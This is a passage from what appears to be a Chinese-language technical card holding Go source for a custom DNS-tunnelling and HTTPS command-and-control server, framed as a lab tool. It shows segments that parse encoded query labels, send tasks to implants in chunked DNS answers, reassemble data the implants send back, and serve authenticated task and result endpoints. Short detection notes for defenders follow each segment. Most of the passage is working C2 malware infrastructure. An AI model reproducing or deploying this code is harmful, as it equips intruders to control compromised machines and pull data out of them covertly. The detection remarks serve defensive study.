func parseQueryName(qname, domain string, f *dnsFrame) (string, error) {
	name := strings.ToLower(strings.TrimSuffix(qname, "."))
	suffix := "." + strings.ToLower(domain)
	if !strings.HasSuffix(name, suffix) {
		return "", errors.New("domain suffix mismatch")
	}
	parts := strings.Split(strings.TrimSuffix(name, suffix), ".")
	// 只允许 <seq>.<session> 两个前缀标签，避免额外子域进入编码
	if len(parts) != 2 {
		return "", errors.New("expected exactly seq and session labels")
	}
	session := parts[1]
	if !hexIDPattern.MatchString(session) {
		return "", errors.New("invalid 16-hex session label")
	}
	decoded, err := decodeSeqLabel(parts[0])
	if err != nil {
		return "", err
	}
	*f = decoded
	return session, nil
}

// newDNSName 把字符串转为 dnsmessage.Name，供构造权威应答的 Owner Name 使用。
func newDNSName(s string) (dnsmessage.Name, error) {
	return dnsmessage.NewName(s)
}
```
条件：见卡头前提；`<session>` 必须为 16 位小写十六进制，`<seq>` 必须是无填充 base32，不接受真实域名后缀。
检测/噪声：本段为纯内存编解码，无独立网络行为；编码后的 `<seq>` 长标签（约 27–61 字符、仅 `[a-z2-7]`）是 DNS 隧道检测的核心特征。

### 9. 权威应答分片（A/AAAA/TXT/NXDOMAIN/dns_idle/TC）

本段按 `DNSMessageType` 构造 `dnsmessage.Message` 权威应答：任务下行按 qtype 切成 A/AAAA/TXT 分片，无任务回 NXDOMAIN 或 `dns_idle`，UDP 超 512 字节时置 `TC=1`。

```go
// 自研DNS与HTTP混合C2服务端.go 第 9/16 段：权威应答分片（A/AAAA/TXT/NXDOMAIN/dns_idle/TC）
// makeNXDOMAIN 构造无 SOA 的 NXDOMAIN 应答，避免解析器施加长负缓存。
func makeNXDOMAIN(req dnsmessage.Message, q dnsmessage.Question) dnsmessage.Message {
	return dnsmessage.Message{
		Header: dnsmessage.Header{
			ID: req.Header.ID, Response: true, Authoritative: true,
			RecursionDesired: req.Header.RecursionDesired, RCode: dnsmessage.RCodeNameError,
		},
		Questions: []dnsmessage.Question{q},
	}
}

// makeIdleAnswer 构造 dns_idle 哨兵应答；A 回 127.0.0.1，AAAA 回 ::1，TXT 回 "idle"。
func makeIdleAnswer(req dnsmessage.Message, q dnsmessage.Question, ttl uint32) dnsmessage.Resource {
	hdr := dnsmessage.ResourceHeader{Name: q.Name, Class: dnsmessage.ClassINET, TTL: ttl}
	switch q.Type {
	case dnsmessage.TypeA:
		hdr.Type = dnsmessage.TypeA
		return dnsmessage.Resource{Header: hdr, Body: &dnsmessage.AResource{A: [4]byte{127, 0, 0, 1}}}
	case dnsmessage.TypeAAAA:
		hdr.Type = dnsmessage.TypeAAAA
		return dnsmessage.Resource{Header: hdr, Body: &dnsmessage.AAAAResource{AAAA: [16]byte{0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1}}}
	case dnsmessage.TypeTXT:
		hdr.Type = dnsmessage.TypeTXT
		return dnsmessage.Resource{Header: hdr, Body: &dnsmessage.TXTResource{TXT: []string{"idle"}}}
	default:
		return dnsmessage.Resource{}
	}
}

// buildChunkAnswer 把 [Start,Stop) 任务分片按 qtype 打包为 A/AAAA/TXT 资源记录。
func buildChunkAnswer(q dnsmessage.Question, chunk []byte, ttl uint32, chunkSize int) (dnsmessage.Resource, error) {
	hdr := dnsmessage.ResourceHeader{Name: q.Name, Class: dnsmessage.ClassINET, TTL: ttl}
	switch q.Type {
	case dnsmessage.TypeTXT:
		if len(chunk) > chunkSize {
			return dnsmessage.Resource{}, errors.New("txt chunk exceeds chunk_size")
		}
		hdr.Type = dnsmessage.TypeTXT
		// base32 无填充串远小于 TXT 单 character-string 的 255 字节上限
		txt := strings.ToLower(b32NoPad.EncodeToString(chunk))
		return dnsmessage.Resource{Header: hdr, Body: &dnsmessage.TXTResource{TXT: []string{txt}}}, nil
	case dnsmessage.TypeA:
		hdr.Type = dnsmessage.TypeA
		var a [4]byte
		copy(a[:], chunk) // 不足 4 字节补零，客户端按 Stop-Start 裁剪
		return dnsmessage.Resource{Header: hdr, Body: &dnsmessage.AResource{A: a}}, nil
	case dnsmessage.TypeAAAA:
		hdr.Type = dnsmessage.TypeAAAA
		var aaaa [16]byte
		copy(aaaa[:], chunk) // 不足 16 字节补零
		return dnsmessage.Resource{Header: hdr, Body: &dnsmessage.AAAAResource{AAAA: aaaa}}, nil
	default:
		return dnsmessage.Resource{}, errors.New("unsupported query type")
	}
}

// buildAuthoritativeResponse 解析单个 Question 并构造权威应答；返回未打包的 dnsmessage.Message。
// 打包、多 Question 合并与 UDP 512 字节截断由 handlePacket 统一完成；内部状态错误返回受控错误。
func buildAuthoritativeResponse(req dnsmessage.Message, q dnsmessage.Question, cfg *Config, store *Store, log *Logger) (dnsmessage.Message, *CardError) {
	var f dnsFrame
	session, err := parseQueryName(q.Name.String(), cfg.DNSDomain, &f)
	if err != nil {
		log.emit("WARN", "dns.nxdomain", "", "", 0, "unknown or malformed query name", logFields{})
		return makeNXDOMAIN(req, q), nil
	}
	if ce := store.touch(session); ce != nil {
		return dnsmessage.Message{}, ce
	}
	resp := dnsmessage.Message{
		Header: dnsmessage.Header{
			ID: req.Header.ID, Response: true, Authoritative: true,
			RecursionDesired: req.Header.RecursionDesired, RCode: dnsmessage.RCodeSuccess,
		},
		Questions: []dnsmessage.Question{q},
	}
	switch f.Type {
	case msgNOP, msgINIT:
		// 心跳与初始化：无任务时回 dns_idle 哨兵地址
		ans := makeIdleAnswer(req, q, cfg.DNSTTL)
		if ans.Body != nil { resp.Answers = []dnsmessage.Resource{ans} }
		log.emit("DEBUG", "dns.heartbeat", session, "", 0, "dns beacon answered with idle sentinel", logFields{})
	case msgPOLL:
		// 仅 A/AAAA/TXT 三类查询承载任务分片，其他类型回 NXDOMAIN
		if q.Type != dnsmessage.TypeA && q.Type != dnsmessage.TypeAAAA && q.Type != dnsmessage.TypeTXT {
			return makeNXDOMAIN(req, q), nil
		}
		task := store.currentTask(session)
		if task == nil || f.Start >= uint32(len(task.Data)) {
			log.emit("INFO", "dns.nxdomain", session, "", 0, "no task chunk available", logFields{})
			return makeNXDOMAIN(req, q), nil
		}
		limit := uint32(cfg.ChunkSize)
		if q.Type == dnsmessage.TypeA { limit = 4 }
		if q.Type == dnsmessage.TypeAAAA { limit = 16 }
		stop := f.Start + limit
		if stop > uint32(len(task.Data)) { stop = uint32(len(task.Data)) }
		chunk := task.Data[f.Start:stop]
		ans, aerr := buildChunkAnswer(q, chunk, cfg.DNSTTL, cfg.ChunkSize)
		if aerr != nil { return dnsmessage.Message{}, newErr(3, "E_VERIFY", "chunk answer build failed") }
		resp.Answers = []dnsmessage.Resource{ans}
		n := len(chunk)
		log.emit("INFO", "dns.task_chunk", session, task.TaskID, 0, "dns task chunk served", logFields{Bytes: &n})
	case msgDataFromImplant:
		_, done := store.putResultChunk(session, f)
		ans := makeIdleAnswer(req, q, cfg.DNSTTL)
		if ans.Body != nil { resp.Answers = []dnsmessage.Resource{ans} }
		n := len(f.Data)
		msg := "dns upstream chunk buffered"
		if done { msg = "dns upstream reassembly completed" }
		log.emit("INFO", "dns.result_chunk", session, "", 0, msg, logFields{Bytes: &n})
	case msgCLOSE:
		store.ackTask(session, "")
		ans := makeIdleAnswer(req, q, cfg.DNSTTL)
		if ans.Body != nil { resp.Answers = []dnsmessage.Resource{ans} }
	case msgClear:
		store.clearChunks(session)
		ans := makeIdleAnswer(req, q, cfg.DNSTTL)
		if ans.Body != nil { resp.Answers = []dnsmessage.Resource{ans} }
	default:
		return makeNXDOMAIN(req, q), nil
	}
	return resp, nil
}
```
条件：见卡头前提；任务需先经 `POST /task` 入队，否则 `msgPOLL` 回 NXDOMAIN；TCP 实例必须同时监听以承接 TC=1 后的重查。
检测/噪声：`dns.task_chunk` 与 `dns.result_chunk` 日志给出分片字节数；低/零 TTL、A/AAAA 合成地址、TXT base32 串与 NXDOMAIN 比例是解析器与 Zeek `dns.log` 的主要观测量。

### 10. DNS UDP/TCP 监听与服务循环

本段实现 UDP/TCP 双实例监听、2 字节长度前缀的 TCP DNS 帧处理与异常报文降级；`handlePacket` 支持一个请求含多个 Question（Go 纯 Go 解析器会合并 A/AAAA 查询），并对超限 UDP 应答置 `TC=1`。

```go
// 自研DNS与HTTP混合C2服务端.go 第 10/16 段：DNS UDP/TCP 监听与服务循环
// DNSServer 持有配置、内存表与日志器，UDP 与 TCP 共享 handlePacket。
type DNSServer struct {
	cfg   *Config
	store *Store
	log   *Logger
	udp   *net.UDPConn
	tcp   net.Listener
	wg    sync.WaitGroup
}

// servfailMessage 构造最小 SERVFAIL 响应，用于内部错误与打包失败兜底。
func servfailMessage(req dnsmessage.Message) []byte {
	out, err := dnsmessage.Message{
		Header: dnsmessage.Header{
			ID: req.Header.ID, Response: true, Authoritative: true,
			RCode: dnsmessage.RCodeServerFailure,
		},
		Questions: req.Questions,
	}.Pack()
	if err != nil { return nil }
	return out
}

// handlePacket 解包 dnsmessage.Message 并逐 Question 生成权威应答；畸形或响应报文返回 nil。
func (d *DNSServer) handlePacket(wire []byte, isUDP bool) []byte {
	var req dnsmessage.Message
	if err := req.Unpack(wire); err != nil || req.Header.Response || len(req.Questions) == 0 {
		d.log.emit("WARN", "dns.malformed", "", "", 3, "malformed or non-query dns message", logFields{})
		return nil
	}
	resp := dnsmessage.Message{
		Header: dnsmessage.Header{
			ID: req.Header.ID, Response: true, Authoritative: true,
			RecursionDesired: req.Header.RecursionDesired, RCode: dnsmessage.RCodeSuccess,
		},
		Questions: req.Questions,
	}
	// Go 纯 Go 解析器可把 A 与 AAAA 合并在一条请求内，逐个 Question 应答后合并 Answers
	for _, q := range req.Questions {
		one, ce := buildAuthoritativeResponse(req, q, d.cfg, d.store, d.log)
		if ce != nil {
			d.log.emit("ERROR", "dns.failed", "", "", ce.Code, "authoritative response failed",
				logFields{Err: func() *string { s := ce.Error(); return &s }()})
			resp.Header.RCode = dnsmessage.RCodeServerFailure
			return servfailMessage(req)
		}
		resp.Answers = append(resp.Answers, one.Answers...)
		if one.Header.RCode == dnsmessage.RCodeServerFailure {
			resp.Header.RCode = dnsmessage.RCodeServerFailure
		} else if one.Header.RCode == dnsmessage.RCodeNameError && resp.Header.RCode == dnsmessage.RCodeSuccess {
			resp.Header.RCode = dnsmessage.RCodeNameError
		}
	}
	out, err := resp.Pack()
	if err != nil { return servfailMessage(req) }
	// 无 EDNS0 时 UDP 上限 512 字节，超限置 TC=1 并清空 Answer 引导改走 TCP
	if isUDP && len(out) > maxUDPAnswer {
		resp.Truncated = true
		resp.Answers = nil
		out, err = resp.Pack()
		if err != nil { return servfailMessage(req) }
		d.log.emit("WARN", "dns.truncated", "", "", 0, "udp response truncated with TC=1", logFields{})
	}
	return out
}

// serveUDP 逐包读取并并发应答；单包上限 4096 字节，超出部分由系统截断。
func (d *DNSServer) serveUDP() {
	buf := make([]byte, 4096)
	for {
		n, addr, err := d.udp.ReadFromUDP(buf)
		if err != nil { return }
		wire := append([]byte(nil), buf[:n]...)
		d.wg.Add(1)
		go func(payload []byte, peer *net.UDPAddr) {
			defer d.wg.Done()
			resp := d.handlePacket(payload, true)
			if len(resp) > 0 {
				_, _ = d.udp.WriteToUDP(resp, peer)
			}
		}(wire, addr)
	}
}

// serveTCPConn 处理单条 TCP 连接上的全部 RFC 1035 长度前缀 DNS 报文。
func (d *DNSServer) serveTCPConn(conn net.Conn) {
	defer conn.Close()
	br := bufio.NewReader(conn)
	bw := bufio.NewWriter(conn)
	for {
		// 每条报文前先读 2 字节大端长度，防止超大帧耗尽内存
		_ = conn.SetDeadline(time.Now().Add(readTimeout))
		var n uint16
		if err := binary.Read(br, binary.BigEndian, &n); err != nil { return }
		wire := make([]byte, n)
		if _, err := io.ReadFull(br, wire); err != nil { return }
		resp := d.handlePacket(wire, false)
		if len(resp) == 0 || len(resp) > 65535 { return }
		if err := binary.Write(bw, binary.BigEndian, uint16(len(resp))); err != nil { return }
		if _, err := bw.Write(resp); err != nil { return }
		if err := bw.Flush(); err != nil { return }
	}
}

// serveTCP 接受 TCP 53 连接并交给 serveTCPConn 处理。
func (d *DNSServer) serveTCP() {
	for {
		conn, err := d.tcp.Accept()
		if err != nil { return }
		d.wg.Add(1)
		go func(c net.Conn) { defer d.wg.Done(); d.serveTCPConn(c) }(conn)
	}
}

// start 同时绑定 UDP 与 TCP 监听；端口占用归 2/E_NET，权限不足归 4/E_PERM。
func (d *DNSServer) start() *CardError {
	udp, err := net.ListenPacket("udp", d.cfg.DNSListenAddr)
	if err != nil {
		if errors.Is(err, syscall.EACCES) || errors.Is(err, syscall.EPERM) {
			return newErr(4, "E_PERM", "dns udp bind denied")
		}
		return newErr(2, "E_NET", "dns udp listen failed")
	}
	tcp, err := net.Listen("tcp", d.cfg.DNSListenAddr)
	if err != nil {
		_ = udp.Close()
		if errors.Is(err, syscall.EACCES) || errors.Is(err, syscall.EPERM) {
			return newErr(4, "E_PERM", "dns tcp bind denied")
		}
		return newErr(2, "E_NET", "dns tcp listen failed")
	}
	d.udp, d.tcp = udp, tcp
	go d.serveUDP()
	go d.serveTCP()
	d.log.emit("INFO", "dns.started", "", "", 0, "dns authoritative listeners started",
		logFields{RemoteAddr: func() *string { s := d.cfg.DNSListenAddr; return &s }()})
	return nil
}

// shutdown 关闭 UDP/TCP 监听并等待在途 goroutine 结束。
func (d *DNSServer) shutdown() {
	if d.udp != nil { _ = d.udp.Close() }
	if d.tcp != nil { _ = d.tcp.Close() }
	d.wg.Wait()
	d.log.emit("INFO", "dns.shutdown", "", "", 0, "dns listeners stopped", logFields{})
}
```
条件：见卡头前提；UDP/TCP 53 需 root，非特权靶场将 `<DNS_LISTEN_ADDR>` 设为 `127.0.0.1:5353` 并把本地解析器指向该端口。
检测/噪声：服务端主机可见 `ss -lntp` 中同一 `<DNS_LISTEN_ADDR>` 的 UDP/TCP LISTEN；解析器日志可见高熵子域、A/AAAA 合成地址与 NXDOMAIN 升高。

### 11. HTTP `POST /result` 鉴权与结果入库

本段实现 HTTPS 结果端点与公共请求校验：Bearer 令牌按 SHA-256 摘要恒定时间比较，严格 JSON 解码后校验 `session_id`/`task_id`/`result_b64`，调用 `Store.completeResult` 完成与 DNS 重装缓冲的配对。

```go
// 自研DNS与HTTP混合C2服务端.go 第 11/16 段：HTTP POST /result 鉴权与结果入库
// HTTPServer 持有配置、内存表、日志器与 TLS 配置，DNS 与 HTTP 共享同一 Store。
type HTTPServer struct {
	cfg    *Config
	store  *Store
	log    *Logger
	tlsCfg *tls.Config
	srv    *http.Server
	ln     net.Listener
}

// statusForCardError 按 D02 第 5.2 节把短码映射到 HTTP 状态码。
func statusForCardError(ce *CardError) int {
	switch ce.Short {
	case "E_ARG", "E_JSON", "E_VERIFY", "E_TYPE", "E_VERSION": return 400
	case "E_AUTH", "E_PERM": return 401
	case "E_FRAME": return 413
	case "E_NOT_FOUND": return 404
	case "E_FRAG", "E_TIMEOUT": return 409
	case "E_RATE_LIMIT": return 429
	default: return 503
	}
}

// writeAPIError 输出 D03 error 信封，rc 取 D02 分类值 0-4，data 为单行说明。
func writeAPIError(w http.ResponseWriter, status int, ce *CardError) {
	if status == 401 { w.Header().Set("WWW-Authenticate", `Bearer realm="cskf"`) }
	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(status)
	_ = json.NewEncoder(w).Encode(map[string]any{
		"v": 1, "type": "error", "sid": "", "tid": "", "seq": 0, "total": 1,
		"enc": "utf8", "ts": time.Now().UTC().Format(time.RFC3339),
		"rc": ce.Code, "err": ce.Short, "data": ce.Detail,
	})
}

// writeAPIOK 输出成功信封，不回显令牌与载荷内容。
func writeAPIOK(w http.ResponseWriter, status int, data string) {
	w.Header().Set("Content-Type", "application/json")
	w.WriteHeader(status)
	_ = json.NewEncoder(w).Encode(map[string]any{
		"v": 1, "type": "ack", "rc": 0, "err": "E_OK", "data": data,
	})
}

// checkBearer 校验恰好一个 Authorization: Bearer <AUTH_TOKEN>，用摘要恒定时间比较。
func (h *HTTPServer) checkBearer(r *http.Request) *CardError {
	values := r.Header.Values("Authorization")
	if len(values) != 1 {
		return newErr(4, "E_AUTH", "authorization header missing or duplicated")
	}
	parts := strings.Fields(values[0])
	if len(parts) != 2 || !strings.EqualFold(parts[0], "Bearer") || !tokenPattern.MatchString(parts[1]) {
		return newErr(4, "E_AUTH", "bearer syntax invalid")
	}
	got := sha256Hex(parts[1])
	want := sha256Hex(h.cfg.AuthToken)
	if !digestEqual([]byte(got), []byte(want)) {
		return newErr(4, "E_AUTH", "token rejected")
	}
	return nil
}

// readStrictJSONBody 统一校验 Content-Type、请求体上限与严格 JSON 对象解码。
func readStrictJSONBody(r *http.Request, dst any) *CardError {
	ct := strings.ToLower(strings.TrimSpace(r.Header.Get("Content-Type")))
	if ct != "application/json" {
		return newErr(3, "E_TYPE", "content-type must be application/json")
	}
	// 多读 1 字节即可判定超限，不把超大请求体载入内存
	raw, err := io.ReadAll(io.LimitReader(r.Body, maxRequestBody+1))
	if err != nil { return newErr(2, "E_NET", "request body read failed") }
	if len(raw) > maxRequestBody { return newErr(3, "E_FRAME", "request body too large") }
	if err := decodeStrictObject(raw, dst); err != nil {
		return newErr(3, "E_JSON", "invalid json object")
	}
	return nil
}

// resultRequest 为 POST /result 的请求体；result_b64 是标准 Base64 编码的结果字节。
type resultRequest struct {
	SessionID string `json:"session_id"`
	TaskID    string `json:"task_id"`
	ResultB64 string `json:"result_b64"`
}

// handleResult 处理 HTTPS POST /result，校验令牌与字段并记录与 DNS 会话的配对结果。
func (h *HTTPServer) handleResult(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost || r.URL.Path != "/result" {
		writeAPIError(w, 404, newErr(1, "E_NOT_FOUND", "endpoint not found"))
		return
	}
	if ce := h.checkBearer(r); ce != nil {
		h.log.emit("WARN", "auth.fail", "", "", ce.Code, "result auth failed",
			logFields{RemoteAddr: &r.RemoteAddr, Err: func() *string { s := ce.Error(); return &s }()})
		writeAPIError(w, statusForCardError(ce), ce)
		return
	}
	// 严格解码请求体，任何格式错误都不修改内存状态
	var req resultRequest
	if ce := readStrictJSONBody(r, &req); ce != nil {
		h.log.emit("WARN", "request.failed", "", "", ce.Code, "result request rejected",
			logFields{RemoteAddr: &r.RemoteAddr, Err: func() *string { s := ce.Error(); return &s }()})
		writeAPIError(w, statusForCardError(ce), ce)
		return
	}
	if !hexIDPattern.MatchString(req.SessionID) || !hexIDPattern.MatchString(req.TaskID) {
		ce := newErr(1, "E_ARG", "invalid session_id or task_id")
		writeAPIError(w, statusForCardError(ce), ce)
		return
	}
	result, err := base64.StdEncoding.DecodeString(req.ResultB64)
	if err != nil || len(result) > maxResultBytes {
		ce := newErr(3, "E_VERIFY", "invalid base64 result or size exceeded")
		writeAPIError(w, statusForCardError(ce), ce)
		return
	}
	if ce := h.store.completeResult(req.SessionID, req.TaskID, result); ce != nil {
		h.log.emit("WARN", "request.failed", req.SessionID, req.TaskID, ce.Code, "result pairing rejected",
			logFields{RemoteAddr: &r.RemoteAddr, Err: func() *string { s := ce.Error(); return &s }()})
		writeAPIError(w, statusForCardError(ce), ce)
		return
	}
	n := len(result)
	msg := "result accepted"
	if h.store.dnsReasmBytes(req.SessionID) > 0 {
		msg = "result paired with dns session reassembly"
	}
	h.log.emit("INFO", "http.result", req.SessionID, req.TaskID, 0, msg,
		logFields{RemoteAddr: &r.RemoteAddr, Bytes: &n})
	writeAPIOK(w, 200, "result accepted")
}
```
条件：见卡头前提；客户端需携带 `<TLS_CA>` 信任的自签证书与有效 `<AUTH_TOKEN>`；请求体为 `application/json` 且 ≤256 KiB。
检测/噪声：`http.result` 日志给出 `session_id`/`task_id`/`bytes` 与配对标记；HTTPS `POST /result` 与同会话 DNS 查询的时间邻近性是跨协议关联线索。

### 12. HTTP `POST /task`、`GET /healthz` 与服务启停

本段提供操作端入队、无鉴权探活端点与 `net/http.Server` 超时/优雅退出；`ErrorLog` 接到 JSON Lines 日志器，避免标准库错误污染 stderr 格式。

```go
// 自研DNS与HTTP混合C2服务端.go 第 12/16 段：HTTP POST /task、GET /healthz 与服务启停
// taskRequest 为 POST /task 请求体，data_b64 为任务原始字节的标准 Base64。
type taskRequest struct {
	SessionID string `json:"session_id"`
	TaskID    string `json:"task_id"`
	DataB64   string `json:"data_b64"`
}

// logWriter 把 net/http.Server 的内部错误转为 D02 WARN 日志。
type logWriter struct{ log *Logger }

// Write 实现 io.Writer；去掉标准库错误尾随换行，避免多行日志。
func (w logWriter) Write(p []byte) (int, error) {
	msg := strings.TrimSpace(string(p))
	if w.log != nil { w.log.emit("WARN", "http.server_error", "", "", 0, msg, logFields{}) }
	return len(p), nil
}

// handleTask 处理操作端 POST /task，把 base64 任务字节写入 Session.NextTask。
func (h *HTTPServer) handleTask(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost || r.URL.Path != "/task" {
		writeAPIError(w, 404, newErr(1, "E_NOT_FOUND", "endpoint not found"))
		return
	}
	if ce := h.checkBearer(r); ce != nil {
		h.log.emit("WARN", "auth.fail", "", "", ce.Code, "task auth failed",
			logFields{RemoteAddr: &r.RemoteAddr, Err: func() *string { s := ce.Error(); return &s }()})
		writeAPIError(w, statusForCardError(ce), ce)
		return
	}
	var req taskRequest
	if ce := readStrictJSONBody(r, &req); ce != nil {
		writeAPIError(w, statusForCardError(ce), ce)
		return
	}
	// Base64 与任务长度校验在入队之前完成，避免污染 NextTask
	data, err := base64.StdEncoding.DecodeString(req.DataB64)
	if err != nil || len(data) > maxResultBytes {
		ce := newErr(3, "E_VERIFY", "invalid base64 task or size exceeded")
		writeAPIError(w, statusForCardError(ce), ce)
		return
	}
	if ce := h.store.enqueueTask(req.SessionID, req.TaskID, data); ce != nil {
		h.log.emit("WARN", "request.failed", req.SessionID, req.TaskID, ce.Code, "task enqueue rejected",
			logFields{RemoteAddr: &r.RemoteAddr, Err: func() *string { s := ce.Error(); return &s }()})
		writeAPIError(w, statusForCardError(ce), ce)
		return
	}
	n := len(data)
	h.log.emit("INFO", "http.task", req.SessionID, req.TaskID, 0, "task enqueued for session",
		logFields{RemoteAddr: &r.RemoteAddr, Bytes: &n})
	writeAPIOK(w, 201, "task enqueued")
}

// handleHealthz 提供无鉴权探活端点，仅返回固定 JSON 字符串。
func (h *HTTPServer) handleHealthz(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet || r.URL.Path != "/healthz" {
		writeAPIError(w, 404, newErr(1, "E_NOT_FOUND", "endpoint not found"))
		return
	}
	writeAPIOK(w, 200, "ok")
}

// newHTTPServer 组装 mux、超时参数与 TLS 1.3 配置；证书由 loadOrCreateTLS 提供。
func newHTTPServer(cfg *Config, store *Store, log *Logger, tlsCfg *tls.Config) *HTTPServer {
	mux := http.NewServeMux()
	h := &HTTPServer{cfg: cfg, store: store, log: log, tlsCfg: tlsCfg}
	mux.HandleFunc("/result", h.handleResult)
	mux.HandleFunc("/task", h.handleTask)
	mux.HandleFunc("/healthz", h.handleHealthz)
	h.srv = &http.Server{
		Handler: mux, TLSConfig: tlsCfg,
		ReadHeaderTimeout: readHeaderTimeout, ReadTimeout: readTimeout,
		WriteTimeout: writeTimeout, IdleTimeout: 60 * time.Second,
		ErrorLog: stdlog.New(logWriter{log: log}, "", 0),
	}
	return h
}

// start 绑定与 DNS 相同的回环/私网 IP 上的 <HTTP_PORT>，以 ServeTLS 启动 TLS 1.3 服务。
// 端口占用归 2/E_NET，权限不足归 4/E_PERM。
func (h *HTTPServer) start() *CardError {
	host, _, ce := validateHostPort(h.cfg.DNSListenAddr)
	if ce != nil { return ce }
	addr := net.JoinHostPort(host, strconv.Itoa(h.cfg.HTTPPort))
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		if errors.Is(err, syscall.EACCES) || errors.Is(err, syscall.EPERM) {
			return newErr(4, "E_PERM", "https bind denied")
		}
		return newErr(2, "E_NET", "https listen failed")
	}
	h.ln = ln
	go func() {
		// TLSConfig.Certificates 已填充，ServeTLS 传入空证书路径直接使用内存证书
		if err := h.srv.ServeTLS(ln, "", ""); err != nil && !errors.Is(err, http.ErrServerClosed) {
			h.log.emit("ERROR", "http.server_error", "", "", 2, "https serve stopped", logFields{})
		}
	}()
	h.log.emit("INFO", "http.started", "", "", 0, "https result endpoint listening", logFields{RemoteAddr: &addr})
	return nil
}

// shutdown 在 ctx 截止前完成优雅退出，超时返回 2/E_TIMEOUT。
func (h *HTTPServer) shutdown(ctx context.Context) *CardError {
	if err := h.srv.Shutdown(ctx); err != nil {
		_ = h.srv.Close()
		return newErr(2, "E_TIMEOUT", "https shutdown timed out")
	}
	return nil
}
```
条件：见卡头前提；`POST /task` 要求会话已由 DNS `msgNOP`/`msgINIT` 建立；只有回环或私网地址可被绑定。
检测/噪声：`http.task` 与 `http.result` 配对日志；TLS 1.3 自签链、固定 CN `cskf-lab-server`、Go TLS 指纹与 `/healthz` 探活是 HTTPS 侧观测点。

### 13. 离线自检 `--selftest`

本段实现不打开监听端口的离线自检：临时目录核对自签证书与 TLS 1.3 下限、`<seq>` 编解码往返与标签长度上限、严格 JSON 重复键拒绝、摘要恒定时间比较以及内存会话/分片/配对状态机。

```go
// 自研DNS与HTTP混合C2服务端.go 第 13/16 段：离线自检 --selftest
// runSelftest 只在内存与系统临时目录执行核对，不绑定端口、不发网络包、不访问真实域名。
func runSelftest(cfg *Config, log *Logger) *CardError {
	tmp, err := os.MkdirTemp("", "cskf-dc2-")
	if err != nil { return newErr(2, "E_INTERNAL", "selftest temp dir failed") }
	defer os.RemoveAll(tmp)
	// 1) 证书生成与加载：在临时目录核对 TLS 1.3 与证书对
	testCfg := *cfg
	testCfg.TLSCA = filepath.Join(tmp, "certs", "ca.crt")
	testCfg.TLSCert = filepath.Join(tmp, "certs", "server.crt")
	testCfg.TLSKey = filepath.Join(tmp, "certs", "server.key")
	tlsCfg, ce := loadOrCreateTLS(&testCfg, log)
	if ce != nil { return ce }
	if tlsCfg.MinVersion != tls.VersionTLS13 || len(tlsCfg.Certificates) != 1 {
		return newErr(3, "E_VERIFY", "tls config check failed")
	}
	// 2) <seq> 编解码往返、标签长度上限与查询名结构
	f := dnsFrame{Type: msgPOLL, ID: 0x01020304, Start: 4, Stop: 20, Size: 64, Data: []byte("cskf-lab")}
	label, err := encodeSeqLabel(f)
	if err != nil || len(label) > maxLabelBytes { return newErr(3, "E_VERIFY", "seq label encode failed") }
	decoded, err := decodeSeqLabel(label)
	if err != nil || decoded.Type != f.Type || decoded.ID != f.ID || decoded.Start != f.Start ||
		decoded.Size != f.Size || !bytes.Equal(decoded.Data, f.Data) {
		return newErr(3, "E_VERIFY", "seq label roundtrip mismatch")
	}
	if _, err := encodeSeqLabel(dnsFrame{Type: msgDataFromImplant, Data: make([]byte, maxChunkSize+1)}); err == nil {
		return newErr(3, "E_VERIFY", "oversize seq label not rejected")
	}
	session := "a1b2c3d4e5f60718"
	qname := strings.ToLower(label) + "." + session + "." + cfg.DNSDomain + "."
	var parsed dnsFrame
	gotSession, err := parseQueryName(qname, cfg.DNSDomain, &parsed)
	if err != nil || gotSession != session || parsed.ID != f.ID {
		return newErr(3, "E_VERIFY", "query name parse check failed")
	}
	// 3) 严格 JSON 与令牌摘要比较
	if decodeStrictObject([]byte(`{"a":1,"a":2}`), &map[string]any{}) == nil {
		return newErr(3, "E_VERIFY", "duplicate key rejection check failed")
	}
	if !digestEqual([]byte(sha256Hex(cfg.AuthToken)), []byte(sha256Hex(cfg.AuthToken))) ||
		digestEqual([]byte(sha256Hex(cfg.AuthToken)), []byte(sha256Hex("wrong-token-00000000"))) {
		return newErr(3, "E_VERIFY", "digest comparison check failed")
	}
	// 4) Store：会话建立、任务入队/读取、上行分片重装与 HTTP 结果幂等配对
	store := newStore(sessionTTL)
	taskID := "0f1e2d3c4b5a6978"
	taskBytes := []byte("cskf-lab-selftest-task")
	if ce := store.touch(session); ce != nil { return ce }
	if ce := store.enqueueTask(session, taskID, taskBytes); ce != nil { return ce }
	task := store.currentTask(session)
	if task == nil || !bytes.Equal(task.Data, taskBytes) {
		return newErr(3, "E_VERIFY", "task queue check failed")
	}
	up := []byte("upstream-ok")
	upFrame := dnsFrame{Type: msgDataFromImplant, Start: 0, Size: uint32(len(up)), Data: up}
	_, done := store.putResultChunk(session, upFrame)
	if !done || store.dnsReasmBytes(session) != len(up) {
		return newErr(3, "E_VERIFY", "dns reassembly check failed")
	}
	if ce := store.completeResult(session, taskID, []byte("result-ok")); ce != nil { return ce }
	if ce := store.completeResult(session, taskID, []byte("result-ok")); ce != nil { return ce }
	if ce := store.completeResult(session, "1111111111111111", []byte("x")); ce == nil {
		return newErr(3, "E_VERIFY", "unknown task rejection check failed")
	}
	if !store.ackTask(session, taskID) || store.currentTask(session) != nil {
		return newErr(3, "E_VERIFY", "task ack check failed")
	}
	log.emit("INFO", "selftest.ok", session, taskID, 0, "offline codec and state machine selftest passed", logFields{})
	fmt.Println("selftest ok: seq_codec=1 tls13=1 store=1 no_network=1")
	return nil
}
```
条件：见卡头前提；`--selftest` 需要系统临时目录可写，证书仅写在临时目录并随退出删除；不创建 `<LOG_FILE>`。
检测/噪声：无监听与网络连接；stderr 输出 `config.loaded` 与 `selftest.ok`，stdout 末行含 `no_network=1`，失败打印 `fatal [<短码>]: <原因>`。

### 14. 回环配对客户端辅助

本段提供 `--labcheck` 使用的本地 TLS 客户端、POST JSON 助手、单 Question 原始 DNS 查询与 `net.Resolver{PreferGo: true, Dial: ...}` 构造器；Dial 忽略系统传入地址，只连本地回环解析器。

```go
// 自研DNS与HTTP混合C2服务端.go 第 14/16 段：回环配对客户端辅助
// localTLSClient 构造只信任 <TLS_CA> 的 HTTPS 客户端，不使用 InsecureSkipVerify。
func localTLSClient(caPath string) (*http.Client, *CardError) {
